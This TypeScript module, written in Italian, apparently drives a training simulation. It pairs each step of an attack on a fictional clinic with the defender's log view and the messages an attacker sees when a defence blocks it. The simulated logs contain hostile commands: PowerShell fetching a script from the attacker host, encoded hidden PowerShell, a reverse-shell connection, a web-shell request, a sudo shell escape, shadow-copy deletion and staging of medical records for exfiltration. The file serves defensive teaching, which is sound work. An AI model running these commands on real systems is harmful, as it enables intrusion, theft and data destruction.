import { hex, internalIp, L, RED_IP, SimCtx, SimLine } from './sim';

/**
 * La vista del difensore: le righe di log REALI che lo stesso attacco lascia
 * nei sistemi della clinica. Il Blue non vede il comando del Red, vede le sue tracce.
 */
interface SocView {
  /** Comando che il SOC usa per leggere quei log. */
  cmd: string;
  righe: (ctx: SimCtx) => SimLine[];
  spiega: string;
}

const SOC: Record<string, SocView> = {
  /* ---- K1 attivi: solo quando lasciano un cubetto ---- */
  'K1-09': {
    cmd: 'tail -f /var/log/suricata/fast.log',
    spiega: 'Suricata riconosce la scansione Nmap dalla forma dei pacchetti (SYN senza completare la connessione) e dalle firme note.',
    righe: (ctx) => [
      L(`11/30-${ctx.clock()}  [**] [1:2010937:3] ET SCAN Suspicious inbound to mySQL port 3306 [**] {TCP} ${RED_IP}:${ctx.int(40000, 60000)} -> 198.51.100.10:3306`, 'warn', 300),
      L(`11/30-${ctx.clock()}  [**] [1:2009582:3] ET SCAN NMAP -sS window 1024 [**] [Priority: 2] {TCP} ${RED_IP} -> 198.51.100.10`, 'err', 200,
        '"window 1024" è un dettaglio dei pacchetti di Nmap: la firma lo riconosce. Lo stesso IP sta bussando a migliaia di porte.'),
    ],
  },
  'K1-10': {
    cmd: 'tail -n 4 /var/log/nginx/access.log',
    spiega: 'Migliaia di richieste a percorsi inesistenti (404) dallo stesso IP in pochi secondi: è uno scanner di directory.',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /admin.bak HTTP/1.1" 404 162 "-" "Mozilla/5.0 (compatible; DirB)"`, 'warn', 200),
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /backup/ HTTP/1.1" 200 1532 "-" "Mozilla/5.0 (compatible; DirB)"`, 'err', 60,
        'In mezzo ai 404 c\'è un 200: lo scanner ha trovato qualcosa. Il SOC ora sa quale percorso proteggere.'),
      L(`[*] ${ctx.int(4000, 4600)} richieste da ${RED_IP} in 94 secondi`, 'info', 200),
    ],
  },
  'K1-11': {
    cmd: 'grep -i wpscan /var/log/nginx/access.log | tail -n 3',
    spiega: 'WPScan si annuncia nel User-Agent e interroga percorsi tipici di WordPress (/wp-json/, ?author=).',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /wp-json/wp/v2/users HTTP/1.1" 200 812 "-" "WPScan v3.8.25"`, 'err', 200,
        'Il server ha restituito l\'elenco degli utenti WordPress a uno scanner: andrebbe disattivato.'),
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /?author=2 HTTP/1.1" 301 0 "-" "WPScan v3.8.25"`, 'warn', 60),
    ],
  },
  'K1-12': {
    cmd: 'tail -n 3 /var/log/nginx/referti_access.log',
    spiega: 'Nikto lascia una firma inconfondibile nel User-Agent e migliaia di richieste "strane" in pochi minuti.',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /view?id=1' HTTP/1.1" 500 431 "-" "Mozilla/5.00 (Nikto/2.5.0)"`, 'err', 200,
        'Un apice nel parametro e una risposta 500 (errore del server): qualcuno sta testando la SQL injection.'),
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /backup/ HTTP/1.1" 200 1532 "-" "Mozilla/5.00 (Nikto/2.5.0)"`, 'warn', 60),
    ],
  },
  'K1-13': {
    cmd: 'wazuh-alerts --last 2',
    spiega: 'Un vulnerability scanner esterno genera centinaia di allarmi diversi in pochi minuti: impossibile non vederlo.',
    righe: () => [
      L(`Rule 31151 (level 10): Multiple web server 400 error codes from same source ip. src: ${RED_IP}`, 'err', 300),
      L(`Rule 40111 (level 10): Multiple authentication failures from ${RED_IP} (OpenVAS default creds check)`, 'err', 100),
    ],
  },
  'K1-14': {
    cmd: 'cctv-soc --events --last 1',
    spiega: 'Telecamere e badge raccontano la ricognizione fisica: una persona che gira per i reparti senza una visita prenotata.',
    righe: (ctx) => [L(`[CCTV ${ctx.clock()}] Corsia B: visitatore senza badge osserva le postazioni per 14 min`, 'warn', 300)],
  },
  'K1-15': {
    cmd: 'helpdesk-tickets --tag sospetto',
    spiega: 'Un operatore attento annota le chiamate insolite: "sondaggi" che fanno domande sulle procedure sono un classico segnale.',
    righe: () => [L('[ticket #4471] Chiamata "sondaggio" con domande su reset password e responsabile IT', 'warn', 300)],
  },

  /* ---- K3 consegna ---- */
  'K3-01': {
    cmd: 'grep "status=sent" /var/log/mail.log | tail -n 3',
    spiega: 'Duecento email identiche da un mittente esterno in due minuti, con un link a un dominio sosia: è una campagna di phishing.',
    righe: (ctx) => [
      L(`Nov 30 ${ctx.clock()} mail postfix/smtp[2231]: ${hex(ctx, 10).toUpperCase()}: to=<v.romano@santavenera.lab>, relay=local, status=sent`, 'plain', 200),
      L(`Nov 30 ${ctx.clock()} mail postfix/cleanup[2230]: header Subject: Aggiornamento turni HR from unknown[${RED_IP}]`, 'warn', 60),
      L('[*] 214 messaggi con lo stesso oggetto in 112 secondi, link -> login.santavenera-portal.org', 'err', 200,
        'Il link punta a un dominio che somiglia a quello della clinica ma non è suo.'),
    ],
  },
  'K3-02': {
    cmd: 'rspamd-log --last 1',
    spiega: 'Email da un dominio sosia con allegato .docm (Word con macro) a un primario: la combinazione è sospetta anche se l\'email arriva da sola.',
    righe: (ctx) => [
      L(`(rspamd) <${hex(ctx, 8)}>; task; rspamd_task_write_log: from=<laboratorio.analisi@santavenera-portal.org> rcpt=<primario@santavenera.lab>`, 'plain', 200),
      L('  symbols: [MIME_DOCM_MACRO(4.0), FROM_LOOKALIKE_DOMAIN(5.0), DMARC_NA(1.0)] score 10.2 / 15', 'err', 100,
        'Il punteggio dei simboli sospetti è alto ma sotto la soglia di rifiuto (15): l\'email passa, a meno che ci sia la sandbox.'),
    ],
  },
  'K3-03': {
    cmd: 'tail -n 2 /var/log/referti/upload.log',
    spiega: 'Un PDF caricato da un IP esterno non associato a nessun paziente: contiene JavaScript incorporato, tipico dei PDF malevoli.',
    righe: (ctx) => [
      L(`[${ctx.clock()}] upload referto_infetto.pdf from ${RED_IP} user=anonymous size=88213`, 'warn', 200),
      L('[pdfid] /JS 1  /JavaScript 1  /OpenAction 1', 'err', 100, '/OpenAction + /JavaScript: il PDF esegue codice appena viene aperto.'),
    ],
  },
  'K3-04': {
    cmd: 'journalctl -k | grep usb | tail -n 2',
    spiega: 'Il kernel registra ogni dispositivo USB: una "tastiera" che compare su un PC dell\'accettazione è sospetta.',
    righe: (ctx) => [
      L(`Nov 30 ${ctx.clock()} ACC-PC03 kernel: usb 1-1: New USB device found, idVendor=05ac, idProduct=0201`, 'warn', 200),
      L(`Nov 30 ${ctx.clock()} ACC-PC03 kernel: input: HID Keyboard as /devices/.../input7`, 'err', 60,
        'Una chiavetta che si dichiara tastiera: è il trucco della Rubber Ducky.'),
    ],
  },
  'K3-05': {
    cmd: 'helpdesk-audit --last 1',
    spiega: 'Un reset di password chiesto per telefono, da un numero esterno, per un utente dell\'amministrazione: andava richiamato al numero interno.',
    righe: (ctx) => [L(`[${ctx.clock()}] RESET PASSWORD m.rinaldi richiesto da +39 3XX XXX 1934 (numero non in rubrica)`, 'warn', 300)],
  },
  'K3-06': {
    cmd: 'badge-ctl log --door corsia-B --last 2',
    spiega: 'Una porta aperta una volta e due persone passate (CCTV): è il tailgating. Il badge clonato ha lo stesso codice di uno vero.',
    righe: (ctx) => [
      L(`[${ctx.clock()}] corsia-B GRANT badge 2004a1b2c3 (Infermiere Marino)`, 'plain', 200),
      L(`[${ctx.clock()}] CCTV corsia-B: 2 persone transitate su 1 apertura`, 'warn', 100),
    ],
  },
  'K3-07': {
    cmd: 'soc-hotline --last 1',
    spiega: 'Una richiesta urgente di account "dal direttore" su una linea esterna: la procedura dice di richiamare sul numero ufficiale.',
    righe: (ctx) => [L(`[${ctx.clock()}] IT-urgenze: chiamata "Direttore Sanitario" da SIP esterno, richiesta account admin`, 'warn', 300)],
  },

  /* ---- K4 sfruttamento ---- */
  'K4-01': {
    cmd: 'edr-cli events --host PRIM-PC01 --last 2',
    spiega: 'Word che avvia PowerShell nascosto e si collega a un IP esterno: la "catena di processi" tradisce la macro malevola.',
    righe: (ctx) => [
      L(`[${ctx.clock()}] PRIM-PC01 WINWORD.EXE -> powershell.exe -w hidden -enc SQBFAFgA...`, 'err', 200,
        'Word non ha motivo di lanciare PowerShell: è il segnale tipico di una macro malevola.'),
      L(`[${ctx.clock()}] PRIM-PC01 powershell.exe -> TCP ${RED_IP}:443 (non categorizzato)`, 'err', 60),
    ],
  },
  'K4-02': {
    cmd: 'tail -n 2 /var/log/sslvpn/access.log',
    spiega: 'Una richiesta anomala a un percorso interno della VPN, senza login, seguita da una connessione in uscita: è l\'exploit.',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "POST /remote/hostcheck_validate HTTP/1.1" 200 - "python-requests/2.31"`, 'err', 200,
        'python-requests: non è un browser, è uno script. Su un percorso pre-login della VPN.'),
      L(`[conntrack] NEW tcp 198.51.100.10 -> ${RED_IP}:4444`, 'err', 60, 'La VPN apre una connessione verso l\'IP dell\'attaccante: reverse shell.'),
    ],
  },
  'K4-03': {
    cmd: 'tail -n 2 /var/log/nginx/access.log',
    spiega: 'Un upload al connettore del plugin vulnerabile seguito da una richiesta a un file .php appena creato.',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "POST /wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php HTTP/1.1" 200`, 'err', 200),
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /wp-content/plugins/wp-file-manager/lib/files/shell.php?cmd=id HTTP/1.1" 200`, 'err', 60,
        'Un file chiamato shell.php con un parametro cmd: non serve essere esperti per capirlo.'),
    ],
  },
  'K4-04': {
    cmd: 'tail -n 3 /var/log/nginx/referti_access.log',
    spiega: 'Le richieste di sqlmap contengono frammenti di SQL nel parametro id: AND, SELECT, SLEEP. Un WAF le blocca.',
    righe: (ctx) => [
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /view?id=1%20AND%201%3D1 HTTP/1.1" 200 "sqlmap/1.8.11"`, 'err', 200,
        '%20AND%201%3D1 è "AND 1=1" codificato: il classico test di SQL injection.'),
      L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /view?id=1%20AND%201%3D2 HTTP/1.1" 200 "sqlmap/1.8.11"`, 'err', 60),
      L(`[*] ${ctx.int(300, 700)} richieste con payload SQL in 3 minuti`, 'warn', 100),
    ],
  },
  'K4-05': {
    cmd: 'grep "Failed password" /var/log/auth.log | tail -n 3',
    spiega: 'Tanti login falliti su utenti DIVERSI dallo stesso IP: non è qualcuno che ha dimenticato la password, è credential stuffing.',
    righe: (ctx) => [
      L(`${ctx.syslog()} portal sshd[1912]: Failed password for a.deluca from ${RED_IP} port ${ctx.int(40000, 60000)}`, 'warn', 150),
      L(`${ctx.syslog()} portal sshd[1912]: Failed password for f.gallo from ${RED_IP} port ${ctx.int(40000, 60000)}`, 'warn', 60),
      L(`${ctx.syslog()} portal sshd[1915]: Accepted password for s.marino from ${RED_IP}`, 'err', 200,
        'Dopo decine di fallimenti, un successo dallo stesso IP: quell\'account è compromesso.'),
    ],
  },
  'K4-06': {
    cmd: 'grep sshd /var/log/iot-gw/auth.log | tail -n 1',
    spiega: 'Un login riuscito con l\'utente "admin" da Internet su un dispositivo IoT: le credenziali di fabbrica sono state usate.',
    righe: (ctx) => [L(`${ctx.syslog()} iot-gw sshd[322]: Accepted password for admin from ${RED_IP} port ${ctx.int(40000, 60000)}`, 'err', 300)],
  },
  'K4-07': {
    cmd: 'Get-WinEvent -FilterHashtable @{LogName="Security";Id=4625,4624} -MaxEvents 2',
    spiega: 'Evento 4625 = login fallito, 4624 = login riuscito. LogonType 10 = desktop remoto. Molti 4625 seguiti da un 4624 = password indovinata.',
    righe: (ctx) => [
      L(`${ctx.clock()}  4625  An account failed to log on. Account: operatore  Source: ${RED_IP}  LogonType: 10`, 'warn', 200),
      L(`${ctx.clock()}  4624  An account was successfully logged on. Account: operatore  Source: ${RED_IP}  LogonType: 10`, 'err', 100),
    ],
  },
  'K4-08': {
    cmd: 'grep Accepted /var/log/vendor-gw/auth.log | tail -n 1',
    spiega: 'L\'account del fornitore usato alle 3 di notte da un IP mai visto: la chiave condivisa è finita in mani sbagliate.',
    righe: (ctx) => [L(`${ctx.syslog()} gw-fornitore sshd[881]: Accepted publickey for maint from ${RED_IP} (prima volta da questo IP)`, 'err', 300)],
  },
  'K4-09': {
    cmd: 'edr-cli events --host CORSIA-PC02 --last 1',
    spiega: 'PowerShell con esecuzione script disabilitata, lanciato da una sessione aperta da ore: qualcuno sta usando un PC incustodito.',
    righe: (ctx) => [L(`[${ctx.clock()}] CORSIA-PC02 powershell.exe -ep bypass -f \\\\${RED_IP}\\share\\dump_session.ps1`, 'err', 300)],
  },
  'K4-10': {
    cmd: 'edr-cli events --host ACC-PC03 --last 1',
    spiega: 'Un eseguibile avviato direttamente dalla chiavetta USB: va bloccato dalla policy.',
    righe: (ctx) => [L(`[${ctx.clock()}] ACC-PC03 E:\\stage2_loader.exe (unsigned) -> TCP ${RED_IP}:443`, 'err', 300)],
  },

  /* ---- K5 installazione ---- */
  'K5-01': {
    cmd: 'find /var/www -name ".*.php" -newer /var/www/index.php',
    spiega: 'Un file PHP nascosto (col punto davanti) creato di recente nella cartella uploads: web shell.',
    righe: () => [L('/var/www/html/uploads/.cache.php', 'err', 400, 'Nella cartella uploads non dovrebbero esserci file .php.')],
  },
  'K5-02': {
    cmd: 'Get-WinEvent -FilterHashtable @{LogName="Security";Id=4698} -MaxEvents 1',
    spiega: 'Evento 4698 = creata un\'attività pianificata. Un file in ProgramData con nome di sistema è un classico della persistenza.',
    righe: (ctx) => [L(`${ctx.clock()}  4698  A scheduled task was created. Task: \\SvHealthSync  Action: C:\\ProgramData\\svchost_upd.exe`, 'err', 300)],
  },
  'K5-03': {
    cmd: 'grep sudo /var/log/auth.log | tail -n 1',
    spiega: 'L\'utente del web server (www-data) che usa sudo: non dovrebbe mai succedere.',
    righe: (ctx) => [L(`${ctx.syslog()} web01 sudo: www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ; -quit`, 'err', 300)],
  },
  'K5-04': {
    cmd: 'wazuh-alerts --rule 92652 --last 2',
    spiega: 'Lo stesso account amministratore che si autentica via rete su molti server in un minuto: movimento laterale (pass-the-hash).',
    righe: (ctx) => [
      L(`Rule 92652: NTLM logon (type 3) admin -> EHR-DB01 from ${internalIp(ctx, 40)}`, 'err', 200),
      L(`Rule 92652: NTLM logon (type 3) admin -> AMM-FS01 from ${internalIp(ctx, 40)}`, 'err', 60),
    ],
  },
  'K5-05': {
    cmd: 'Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 1',
    spiega: 'PowerShell con comando codificato (-enc) lanciato via WMI da remoto: strumenti legittimi usati in modo illegittimo.',
    righe: (ctx) => [L(`${ctx.clock()}  4104  Script block: powershell -enc JABjAD0ATgBlAHcA... (parent: WmiPrvSE.exe)`, 'err', 300)],
  },
  'K5-06': {
    cmd: 'wazuh-alerts --rule 92810 --last 2',
    spiega: 'Lo stesso cookie di sessione / token OAuth usato da due IP e User-Agent diversi a pochi secondi di distanza: classico segnale di session hijacking.',
    righe: (ctx) => [
      L(`${ctx.clock()}  Rule 92810: OAuth token reuse from anomalous IP ${RED_IP} (user=dr.bianchi)`, 'err', 250),
    ],
  },
  'K5-07': {
    cmd: 'auditctl -l && tail -n 2 /var/log/audit/audit.log',
    spiega: 'Archiviazione e cifratura massiva di referti in /tmp: segnale tipico di staging locale prima di un\'esfiltrazione.',
    righe: (ctx) => [
      L(`${ctx.clock()}  EXECVE tar -czf /tmp/.sv_stage.tar.gz /var/ehr/referti -> openssl enc`, 'err', 250),
    ],
  },
  'K5-08': {
    cmd: 'idp-audit --event mfa_push_denied --last 20',
    spiega: 'Una raffica di richieste MFA rifiutate seguita da un\'approvazione improvvisa segnala un attacco di MFA Fatigue.',
    righe: (ctx) => [
      L(`${ctx.clock()}  IdP ALERT: 18 denied MFA push requests for m.rossi in 3m -> #19 APPROVED from ${RED_IP}`, 'err', 250),
    ],
  },

  /* ---- K6 comando e controllo ---- */
  'K6-01': {
    cmd: 'zeek-cut ts id.orig_h id.resp_h server_name < ssl.log | tail -n 3',
    spiega: 'Lo stesso PC si collega allo stesso dominio sconosciuto ogni 30-90 secondi, giorno e notte: è il battito di un beacon.',
    righe: (ctx) => [
      L(`${ctx.clock()}  10.10.20.14  ${RED_IP}  cdn-updates.lab`, 'warn', 200),
      L(`${ctx.clock()}  10.10.20.14  ${RED_IP}  cdn-updates.lab`, 'warn', 60),
      L('[*] beacon score 0.94: intervallo regolare con jitter, dominio registrato 6 giorni fa', 'err', 200),
    ],
  },
  'K6-02': {
    cmd: 'zeek-cut query qtype_name < dns.log | tail -n 2',
    spiega: 'Nomi DNS lunghissimi e casuali, tutti verso lo stesso dominio, con record TXT: sono dati nascosti nel DNS.',
    righe: (ctx) => [
      L(`${hex(ctx, 30)}.cdn-sv.net  TXT`, 'err', 200),
      L(`${hex(ctx, 30)}.cdn-sv.net  TXT`, 'err', 60),
      L(`[*] 1.812 query TXT verso cdn-sv.net in 10 minuti (normale: ~0)`, 'warn', 100),
    ],
  },
  'K6-03': {
    cmd: 'tail -n 2 /var/log/suricata/fast.log',
    spiega: 'Le telecamere che fanno scansioni telnet e parlano con un server esterno: sono state reclutate in una botnet.',
    righe: (ctx) => [
      L(`11/30-${ctx.clock()}  [**] ET TROJAN Mirai Variant User-Agent [**] {TCP} 10.10.60.21 -> ${RED_IP}:23`, 'err', 300),
    ],
  },
  'K6-04': {
    cmd: 'zeek-cut ts id.orig_h host uri < http.log | grep webhook | tail -n 2',
    spiega: 'Un server EHR che invia POST periodici a un webhook cloud esterno non autorizzato indica un canale C2 mascherato da SaaS.',
    righe: (ctx) => [
      L(`${ctx.clock()}  10.10.20.14  hooks.cloud-relay.example  POST /v1/sync (every 60s)`, 'err', 250),
    ],
  },
  'K6-05': {
    cmd: 'zeek-cut ts id.orig_h server_name < ssl.log | grep telegram | tail -n 2',
    spiega: 'Richieste periodiche alle API di un bot Telegram provenienti da un server clinico interno segnalano un canale C2 via messaggistica.',
    righe: (ctx) => [
      L(`${ctx.clock()}  10.10.20.14  api.telegram.org  HTTPS polling (bot getUpdates)`, 'err', 250),
    ],
  },

  /* ---- K7 obiettivi ---- */
  'K7-01': {
    cmd: 'tail -n 1 /var/log/postgresql/ehr-audit.log',
    spiega: 'L\'audit del database registra chi legge cosa. Un account di sola lettura che fa SELECT * su tutte le cartelle è anomalo.',
    righe: (ctx) => [L(`${ctx.clock()} AUDIT: SESSION,1,1,READ,SELECT,TABLE,cartelle_cliniche,"SELECT * FROM cartelle_cliniche LIMIT 50",user=ehr_ro,host=${internalIp(ctx, 20)}`, 'err', 300)],
  },
  'K7-02': {
    cmd: 'nfdump -s dstip/bytes -n 1',
    spiega: 'Centinaia di MB in uscita verso un IP mai visto, subito dopo un pg_dump: esfiltrazione.',
    righe: (ctx) => [L(`Top 1 Dst IP: ${RED_IP}  Bytes: ${ctx.int(180, 260)}.4 M  Flows: 1  Duration: 62s`, 'err', 400)],
  },
  'K7-03': {
    cmd: 'grep backup /var/log/nginx/access.log | tail -n 1',
    spiega: 'Qualcuno ha scaricato il dump dal sito. 48 MB da un IP esterno: i dati sono già fuori.',
    righe: (ctx) => [L(`${RED_IP} - - [30/Nov/2026:${ctx.clock()}] "GET /backup/ehr_dump_2026.sql.gz HTTP/1.1" 200 48211096 "Wget/1.21"`, 'err', 300)],
  },
  'K7-04': {
    cmd: 'tail -n 1 /var/log/postgresql/ehr-audit.log',
    spiega: 'Un UPDATE sulle terapie fuori orario e da un host che non è un PC di reparto: alterazione dei dati.',
    righe: (ctx) => [L(`${ctx.clock()} AUDIT: SESSION,1,1,WRITE,UPDATE,TABLE,cartelle_cliniche,"UPDATE cartelle_cliniche SET terapia=...",user=ehr_admin`, 'err', 300)],
  },
  'K7-05': {
    cmd: 'edr-cli events --severity critical --last 2',
    spiega: 'Migliaia di file rinominati con la stessa estensione in pochi secondi: è la firma del ransomware.',
    righe: (ctx) => [
      L(`[${ctx.clock()}] EHR-FS01 sv-crypt.exe: ${ctx.int(3000, 6000)} file rinominati *.locked in 20s`, 'err', 300),
      L(`[${ctx.clock()}] EHR-FS01 vssadmin.exe delete shadows /all /quiet`, 'err', 60,
        'Cancella le copie di sicurezza di Windows: i ransomware lo fanno sempre prima di cifrare.'),
    ],
  },
  'K7-06': {
    cmd: 'ss -s && netstat -an | grep SYN_RECV | wc -l',
    spiega: 'Decine di migliaia di connessioni "a metà" (SYN_RECV): il server aspetta risposte che non arriveranno mai. È un SYN flood.',
    righe: (ctx) => [L(`TCP: ${ctx.int(40000, 70000)} (estab 212, closed 0, timewait 30)`, 'warn', 300), L(`${ctx.int(38000, 64000)}`, 'err', 100)],
  },
  'K7-07': {
    cmd: 'threat-intel --leaksites --org "Clinica Santa Venera"',
    spiega: 'Il monitoraggio dei siti di leak trova la clinica nell\'elenco delle vittime: è doppia estorsione.',
    righe: () => [L('[!] Nuova vittima pubblicata: "Clinica Santa Venera" — countdown 48h', 'err', 400)],
  },
  'K7-08': {
    cmd: 'social-watch --brand SantaVenera --last 1',
    spiega: 'Un "comunicato" su un dominio che non è della clinica circola sui social: è disinformazione.',
    righe: () => [L('[!] santavenera-news.org/comunicato-urgente — 340 condivisioni, dominio registrato ieri', 'err', 400)],
  },
  'K7-09': {
    cmd: 'social-watch --account @ClinicaSantaVenera --logins',
    spiega: 'Un login all\'account ufficiale da un paese mai visto, con un cookie di sessione e senza MFA: account compromesso.',
    righe: () => [L(`[!] Login da ${RED_IP} (cookie di sessione riutilizzato, nessuna MFA) -> nuovo post pubblicato`, 'err', 400)],
  },
};

export function socView(redId: string): SocView | null {
  return SOC[redId] ?? null;
}

/* ------------------------------------------------------------------ */
/*  Cosa vede il Red quando una difesa lo ferma                         */
/* ------------------------------------------------------------------ */

const BLOCCO_RED: Record<string, (ctx: SimCtx) => SimLine[]> = {
  'BP-03': () => [L('[-] Login OK, ma: "Approva la richiesta sulla chiave di sicurezza" — timeout', 'err', 600, 'La password era giusta, ma senza il secondo fattore (MFA) non si entra.')],
  'BP-04': () => [L('[-] HTTP/1.1 403 Forbidden  (ModSecurity: Access denied with code 403, rule 942100 "SQL Injection Attack")', 'err', 500, 'Il WAF ha riconosciuto il payload nella richiesta e l\'ha scartata prima che arrivasse all\'applicazione.')],
  'BP-05': () => [L('[-] connect to 10.10.20.14 port 445: Connection timed out', 'err', 900, 'Il firewall interno scarta i pacchetti: la segmentazione impedisce di raggiungere quella zona della rete.')],
  'BP-06': () => [L('<-  550 5.7.1 Message rejected: attachment quarantined by sandbox (macro downloader)', 'err', 600, 'La sandbox ha aperto l\'allegato, ha visto la macro scaricare qualcosa e ha rifiutato l\'email.')],
  'BP-07': () => [L('[-] Nessun click. La vittima ha usato il pulsante "Segnala phishing".', 'err', 700, 'La formazione ha funzionato: il personale ha riconosciuto l\'inganno.')],
  'BP-08': () => [L('[transcript] Helpdesk: "La richiamo io sul numero interno registrato." — chiamata chiusa', 'err', 700, 'La procedura di callback rende inutile fingersi qualcun altro al telefono.')],
  'BP-09': () => [L('[-] usbguard: device rejected / badge negato al varco', 'err', 600)],
  'BP-10': () => [L('Permission denied (publickey).', 'err', 500, 'La chiave del fornitore è stata revocata.')],
  'BP-11': () => [L('[-] Access is denied. (0x80070005)', 'err', 500, 'L\'account non ha più privilegi da amministratore: il minimo privilegio limita i danni.')],
  'BP-14': () => [L('[-] I pazienti segnalano il messaggio come truffa: "la clinica ci aveva avvisati"', 'err', 600)],
  'BD-01': () => [L('[-] Sessione terminata dopo correlazione SIEM', 'err', 600)],
  'BD-02': () => [L('[-] Connection reset by peer (IPS drop)', 'err', 600, 'L\'IDS in modalità prevenzione ha riconosciuto la firma e ha chiuso la connessione.')],
  'BD-03': () => [L(`[-] IP ${RED_IP} bannato da fail2ban (nginx-badbots)`, 'err', 600)],
  'BD-04': () => [L('[-] Meterpreter session 1 closed. Reason: Died', 'err', 700, 'L\'EDR ha visto il comportamento sospetto e ha terminato il processo: la sessione muore.')],
  'BD-05': () => [L('ERROR:  permission denied for table cartelle_cliniche (account sospeso da DLP)', 'err', 600)],
  'BD-06': () => [L('[-] Dominio sosia segnalato e bloccato dai browser (Safe Browsing)', 'err', 600)],
  'BD-07': () => [L('[ops] Vigilanza: "Mi scusi, lei chi è? Mi mostra il badge?"', 'err', 600)],
  'BD-08': () => [L('[-] La vittima ha segnalato la richiesta al canale interno: procedura bloccata', 'err', 600)],
  'BD-13': () => [L('[-] Hai letto la cartella civetta: allarme scattato, sessione bruciata', 'err', 600, 'L\'honeypot è un record che nessuno legge mai: chi lo apre si tradisce.')],
  'BR-02': () => [L('[-] Beacon lost: host isolato dalla rete', 'err', 700, 'Il PC è stato staccato dalla rete: il malware è ancora lì ma non può comunicare.')],
  'BR-08': () => [L('[-] DNS_PROBE_FINISHED_NXDOMAIN: santavenera-portal.org sospeso', 'err', 600)],
  'BR-09': () => [L('[-] Post rimosso, account ripristinato dai legittimi proprietari', 'err', 600)],
};

export function bloccoVistoDalRed(ctx: SimCtx): SimLine[] {
  const out = ctx.difese.flatMap((id) => (BLOCCO_RED[id] ? BLOCCO_RED[id](ctx) : []));
  return out.length ? out : [L('[-] Connection reset by peer', 'err', 600)];
}

